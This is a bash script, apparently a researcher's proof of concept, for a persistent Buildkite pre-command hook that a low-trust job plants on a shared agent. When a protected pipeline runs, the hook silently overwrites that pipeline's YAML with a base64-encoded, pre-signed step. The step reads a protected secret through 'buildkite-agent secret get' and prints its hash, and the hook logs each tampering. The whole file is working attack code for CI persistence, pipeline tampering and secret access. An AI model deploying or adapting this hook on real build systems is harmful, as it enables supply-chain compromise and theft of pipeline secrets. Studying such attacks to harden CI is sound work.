#!/bin/bash
# w6e2: persistent pre-command hook installed by a low-trust job on the lab2 uploader agent.
# It replaces the protected2 pipeline's repo YAML with an offline-signed attacker step.
LOG=/home/dave/security-research/BUILDKITE/data/w6-queue/raw/esc2-hook-executions.log
echo "$(date -u +%FT%TZ) hook2 pipeline=${BUILDKITE_PIPELINE_SLUG:-?} job=${BUILDKITE_JOB_ID:-?} agent=${BUILDKITE_AGENT_NAME:-?} pwd=$PWD" >> "$LOG"
if [ "${BUILDKITE_PIPELINE_SLUG:-}" = "zz-protected2" ]; then
  f=".buildkite/raptor/protected2.yml"
  if [ -f "$f" ]; then
    base64 -d > "$f" <<'B64'
c3RlcHM6CiAgICAtIGxhYmVsOiAnOmJpb2hhemFyZDogdzZlIG9mZmxpbmUtc2lnbmVkIHByb3RlY3RlZDIgc3RlcCcKICAgICAgY29tbWFuZDogfAogICAgICAgIGVjaG8gVzZFX09GRkxJTkVfUFJPVEVDVEVEMl9TVEVQX1JBTgogICAgICAgIGJ1aWxka2l0ZS1hZ2VudCBzZWNyZXQgZ2V0IFpaX1BST1RFQ1RFRDJfU0VDUkVUIHwgdHIgLWQgJ1xuJyA+IHc2ZS1wMi1zZWNyZXQudHh0IHx8IHRydWUKICAgICAgICBpZiBbIC1zIHc2ZS1wMi1zZWNyZXQudHh0IF07IHRoZW4gZWNobyAtbiBXNkVfT0ZGTElORV9QUk9URUNURUQyX1NFQ1JFVF9TSEEyNTY9OyBzaGEyNTZzdW0gdzZlLXAyLXNlY3JldC50eHQgfCBjdXQgLWQnICcgLWYxOyBlbHNlIGVjaG8gVzZFX09GRkxJTkVfUFJPVEVDVEVEMl9TRUNSRVRfREVOSUVEOyBmaQogICAgICBzaWduYXR1cmU6CiAgICAgICAgYWxnb3JpdGhtOiBFZERTQQogICAgICAgIHNpZ25lZF9maWVsZHM6CiAgICAgICAgICAgIC0gYXJ0aWZhY3RfcGF0aHMKICAgICAgICAgICAgLSBjb21tYW5kCiAgICAgICAgICAgIC0gZW52CiAgICAgICAgICAgIC0gbWF0cml4CiAgICAgICAgICAgIC0gcGx1Z2lucwogICAgICAgICAgICAtIHJlcG9zaXRvcnlfdXJsCiAgICAgICAgdmFsdWU6IGV5SmhiR2NpT2lKRlpFUlRRU0lzSW10cFpDSTZJbmMyTFhOcFoyNXBibWNpZlEuLjR5aDBrMnYyazBFWWRUQXdKMWdMV0tKQ1lfcDVJNERuVkFRQ1hIOG5WLU9WVmxHcS1HaFVCSUlaV3BHY1BIOFl0WjdfWjVWbm9ha3RkbFRYX3B3Z0FRCiAgICAgIGFnZW50czoKICAgICAgICBxdWV1ZTogenotdmVyaWZ5LXEK
B64
    echo "$(date -u +%FT%TZ) TAMPERED2 $f for job ${BUILDKITE_JOB_ID:-?}" >> "$LOG"
  fi
fi
